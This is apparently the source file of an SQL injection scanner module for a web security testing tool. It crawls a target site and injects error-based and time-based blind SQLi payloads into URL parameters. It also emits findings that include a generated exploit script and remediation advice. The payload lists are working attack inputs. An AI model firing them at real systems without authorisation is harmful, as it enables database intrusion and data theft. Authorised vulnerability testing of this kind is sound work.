import asyncio
import re
import json
from typing import List, Dict, Any, Optional
from urllib.parse import urljoin, parse_qs, urlparse, urlencode
import httpx
from bs4 import BeautifulSoup
import time

from app.auth.handler import AuthHandler

class SQLiScanner:
    """SQL Injection Scanner - Core Module"""
    
    def __init__(self):
        self.name = "sqli-scanner"
        self.version = "0.1.0"
        self.owasp_categories = ["A03:2021-Injection"]
        self.cwe_ids = ["CWE-89"]
        
        # SQL Injection payloads for detection
        self.error_payloads = [
            "'",
            "''",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "' OR 1=1",
            "' OR 1=1 --",
            "' OR 1=1#",
            "' OR 1=1/*",
            "') OR '1'='1",
            "') OR ('1'='1",
            "\" OR \"1\"=\"1",
            "\" OR 1=1 --",
            "1' AND 1=1 --",
            "1' AND 1=2 --",
            "1' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL --",
            "' UNION SELECT NULL,NULL --",
            "' UNION SELECT NULL,NULL,NULL --",
        ]
        
        # Time-based blind SQLi payloads
        self.time_payloads = [
            ("' OR SLEEP(5) --", 5),
            ("' OR pg_sleep(5) --", 5),  # PostgreSQL
            ("' OR (SELECT * FROM (SELECT(SLEEP(5)))a) --", 5),  # MySQL
            ("'; WAITFOR DELAY '0:0:5' --", 5),  # MSSQL
            ("'||dbms_pipe.receive_message(('a'),5)||'", 5),  # Oracle
            ("1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)", 5),
        ]
        
        # Error signatures for detection
        self.error_signatures = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"valid MySQL result",
            r"MySqlClient\\.",
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_.*",
            r"valid PostgreSQL result",
            r"Npgsql\\.",
            r"Driver.*SQL.*Server",
            r"OLE DB.*SQL.*Server",
            r"(\\W|^)SQL.*Server.*Driver",
            r"Warning.*mssql_.*",
            r"(\\W|^)SQL.*Server.*[0-9a-fA-F]{8}",
            r"Exception.*Oracle",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_.*",
            r"Warning.*ora_.*",
            r"SQLite/JDBCDriver",
            r"SQLite.Exception",
            r"System.Data.SQLite.SQLiteException",
            r"Warning.*sqlite_.*",
            r"Warning.*SQLite3::",
            r"\\[Microsoft\\]\\[ODBC",
            r"Microsoft Access Driver",
            r"ODBC Microsoft Access",
            r"Syntax error.*in query expression",
        ]
    
    async def scan(self, target, config: Dict[str, Any]) -> List[Dict[str, Any]]:
        """Main scan method"""
        findings = []
        rate_limit = config.get("rate_limit", 10)
        enable_exploitation = config.get("enable_exploitation", True)
        
        # Get authentication headers if configured
        auth_handler = AuthHandler()
        auth_headers = await auth_handler.get_auth_headers(target)
        
        # Merge headers
        headers = target.headers or {"User-Agent": "WAPTP-Security-Scanner/0.1.0"}
        headers.update(auth_headers)
        
        async with httpx.AsyncClient(
            timeout=30.0,
            follow_redirects=True,
            headers=headers
        ) as client:
            
            # Crawl target
            urls_to_test = await self._crawl(client, str(target.url), target.max_depth)
            
            # Test each URL for SQLi
            for url in urls_to_test[:50]:  # Limit to 50 URLs per scan
                url_findings = await self._test_url(client, url, enable_exploitation)
                findings.extend(url_findings)
                
                # Rate limiting
                await asyncio.sleep(1.0 / rate_limit)
        
        return findings
    
    async def _crawl(self, client: httpx.AsyncClient, start_url: str, max_depth: int) -> List[str]:
        """Basic crawler to discover URLs with forms"""
        visited = set()
        to_visit = [(start_url, 0)]
        urls = [start_url]
        
        while to_visit:
            url, depth = to_visit.pop(0)
            if url in visited or depth >= max_depth:
                continue
            visited.add(url)
            
            try:
                response = await client.get(url)
                if response.status_code == 200 and "text/html" in response.headers.get("content-type", ""):
                    soup = BeautifulSoup(response.text, "html.parser")
                    
                    # Find all links
                    for link in soup.find_all("a", href=True):
                        href = link["href"]
                        full_url = urljoin(url, href)
                        if full_url not in visited and urlparse(full_url).query:
                            urls.append(full_url)
                            to_visit.append((full_url, depth + 1))
                    
                    # Find forms
                    for form in soup.find_all("form"):
                        action = form.get("action", url)
                        full_action = urljoin(url, action)
                        if full_action not in visited:
                            urls.append(full_action)
            except Exception:
                pass
        
        return urls
    
    async def _test_url(self, client: httpx.AsyncClient, url: str, enable_exploitation: bool) -> List[Dict[str, Any]]:
        """Test a single URL for SQL Injection vulnerabilities"""
        findings = []
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            return findings
        
        # Test each parameter
        for param_name in params.keys():
            # Test for error-based SQLi
            error_finding = await self._test_error_based(client, url, param_name, params)
            if error_finding:
                findings.append(error_finding)
                continue
            
            # Test for time-based blind SQLi (only if exploitation enabled)
            if enable_exploitation:
                time_finding = await self._test_time_based(client, url, param_name, params)
                if time_finding:
                    findings.append(time_finding)
        
        return findings
    
    async def _test_error_based(self, client: httpx.AsyncClient, url: str, param_name: str, params: dict) -> Optional[Dict[str, Any]]:
        """Test for error-based SQL injection"""
        parsed = urlparse(url)
        
        # Get baseline response
        try:
            baseline_response = await client.get(url)
            baseline_text = baseline_response.text
        except Exception:
            return None
        
        for payload in self.error_payloads[:10]:  # Test with first 10 payloads
            try:
                test_params = params.copy()
                test_params[param_name] = [payload]
                test_query = urlencode(test_params, doseq=True)
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{test_query}"
                
                response = await client.get(test_url)
                
                # Check for SQL error signatures
                for signature in self.error_signatures:
                    if re.search(signature, response.text, re.IGNORECASE):
                        if signature not in baseline_text:  # New error appeared
                            return self._create_finding(
                                url=url,
                                parameter=param_name,
                                payload=payload,
                                response=response,
                                sqli_type="error-based",
                                signature=signature,
                                verified=True
                            )
                
                # Check for significant content difference (possible error page)
                if len(response.text) < len(baseline_text) * 0.5 or len(response.text) > len(baseline_text) * 2:
                    if any(keyword in response.text.lower() for keyword in ["error", "syntax", "sql", "database"]):
                        return self._create_finding(
                            url=url,
                            parameter=param_name,
                            payload=payload,
                            response=response,
                            sqli_type="error-based",
                            signature="Anomaly detection",
                            verified=False
                        )
                        
            except Exception:
                continue
        
        return None
    
    async def _test_time_based(self, client: httpx.AsyncClient, url: str, param_name: str, params: dict) -> Optional[Dict[str, Any]]:
        """Test for time-based blind SQL injection"""
        parsed = urlparse(url)
        
        for payload, delay in self.time_payloads[:3]:  # Test with first 3 payloads
            try:
                test_params = params.copy()
                test_params[param_name] = [payload]
                test_query = urlencode(test_params, doseq=True)
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{test_query}"
                
                start_time = time.time()
                response = await client.get(test_url, timeout=delay + 10)
                elapsed = time.time() - start_time
                
                # If response took significantly longer, likely time-based SQLi
                if elapsed >= delay * 0.8:  # Allow 20% variance
                    return self._create_finding(
                        url=url,
                        parameter=param_name,
                        payload=payload,
                        response=response,
                        sqli_type="time-based blind",
                        signature=f"Response delayed by {elapsed:.1f}s (expected {delay}s)",
                        verified=True
                    )
                    
            except httpx.TimeoutException:
                # Timeout likely means time-based SQLi worked
                return self._create_finding(
                    url=url,
                    parameter=param_name,
                    payload=payload,
                    response=None,
                    sqli_type="time-based blind",
                    signature=f"Request timeout after {delay}s",
                    verified=True
                )
            except Exception:
                continue
        
        return None
    
    def _create_finding(self, url: str, parameter: str, payload: str, response: httpx.Response, 
                       sqli_type: str, signature: str, verified: bool) -> Dict[str, Any]:
        """Create a finding dictionary"""
        from datetime import datetime
        
        severity = "critical" if verified and sqli_type == "error-based" else "high"
        confidence = "certain" if verified else "high"
        
        # Generate curl command for reproduction
        curl_cmd = f"curl -X GET '{url}' -H 'User-Agent: WAPTP-Security-Scanner/0.1.0'"
        
        # Generate exploit script
        escaped_payload = payload.replace('"', '\\"')
        exploit_script = f"""#!/usr/bin/env python3
# SQL Injection Exploit Script - Generated by WAPTP
import requests
import urllib.parse

url = "{url}"
payload = "{escaped_payload}"

# Test the vulnerability
parsed = urllib.parse.urlparse(url)
params = urllib.parse.parse_qs(parsed.query)
params['{parameter}'] = [payload]
new_query = urllib.parse.urlencode(params, doseq=True)
test_url = f"{{parsed.scheme}}://{{parsed.netloc}}{{parsed.path}}?{{new_query}}"

response = requests.get(test_url, headers={"User-Agent": "WAPTP-Security-Scanner/0.1.0"})
print(f"URL: {{test_url}}")
print(f"Status: {{response.status_code}}")
print(f"Response length: {{len(response.text)}}")

# Check for SQL errors
sql_errors = ["SQL syntax", "mysql", "postgresql", "oracle", "sqlite", "mssql"]
found_errors = [e for e in sql_errors if e.lower() in response.text.lower()]
if found_errors:
    print(f"SQL errors found: {{found_errors}}")
"""
        
        response_data = f"Status: {response.status_code}, Length: {len(response.text)}" if response else "Timeout (likely vulnerable)"
        
        return {
            "module_name": self.name,
            "module_type": "core",
            "title": f"SQL Injection ({sqli_type}) in parameter '{parameter}'",
            "description": f"""A {sqli_type} SQL Injection vulnerability was found in the '{parameter}' parameter at {url}.

The application constructs SQL queries using user-controlled input without proper parameterization, allowing an attacker to manipulate the database query structure.

Payload used: {payload}
Detection method: {signature}
Verification: {'Confirmed' if verified else 'Pattern match - requires verification'}

Impact:
- Data exfiltration from the database
- Authentication bypass
- Data modification or deletion
- Potential server compromise (depending on database user privileges)""",
            "severity": severity,
            "confidence": confidence,
            "cvss_score": 9.8 if verified else 8.5,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" if verified else "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N",
            "cwe_id": "CWE-89",
            "owasp_category": "A03:2021-Injection",
            "url": url,
            "parameter": parameter,
            "method": "GET",
            "evidence": [
                {
                    "type": "request",
                    "data": f"GET {url} HTTP/1.1",
                    "timestamp": datetime.utcnow().isoformat(),
                    "metadata": {"payload": payload, "type": sqli_type}
                },
                {
                    "type": "response",
                    "data": response_data,
                    "timestamp": datetime.utcnow().isoformat(),
                    "metadata": {"signature": signature, "verified": verified}
                }
            ],
            "poc": {
                "description": f"SQL Injection ({sqli_type}) in {parameter} parameter",
                "curl_command": curl_cmd,
                "reproduction_steps": [
                    f"1. Identify the vulnerable endpoint: {url}",
                    f"2. Modify the '{parameter}' parameter to include: {payload}",
                    "3. Submit the request",
                    f"4. Observe {signature}"
                ],
                "request_raw": f"GET {url} HTTP/1.1\\r\\nHost: {urlparse(url).netloc}\\r\\nUser-Agent: WAPTP-Security-Scanner/0.1.0\\r\\n\\r\\n",
                "response_raw": f"HTTP/1.1 {response.status_code} {response.reason_phrase}\\r\\n" + ("\\r\\n".join([f"{k}: {v}" for k, v in response.headers.items()]) if response else "Timeout"),
                "exploit_script": exploit_script,
                "verified": verified,
                "verification_method": "exploitation" if verified else "pattern_match"
            },
            "tags": ["sqli", "sql-injection", sqli_type.replace(" ", "-"), "injection", "database"],
            "references": [
                "https://owasp.org/www-community/attacks/SQL_Injection",
                "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
                "https://cwe.mitre.org/data/definitions/89.html",
                "https://portswigger.net/web-security/sql-injection"
            ],
            "remediation": """To fix this vulnerability:

1. Use parameterized queries (prepared statements) exclusively
2. Use ORM frameworks that handle parameterization automatically
3. Input validation using whitelist approach
4. Least privilege database accounts
5. Web Application Firewall (WAF) as defense in depth

Example fix (Python/psycopg2):
    # VULNERABLE:
    cursor.execute(f"SELECT * FROM users WHERE id = '{user_id}'")
    
    # SECURE:
    cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))

Example fix (Python/SQLAlchemy):
    # SECURE - Uses parameterization automatically
    User.query.filter_by(id=user_id).first()

NEVER concatenate user input into SQL queries."""
        }
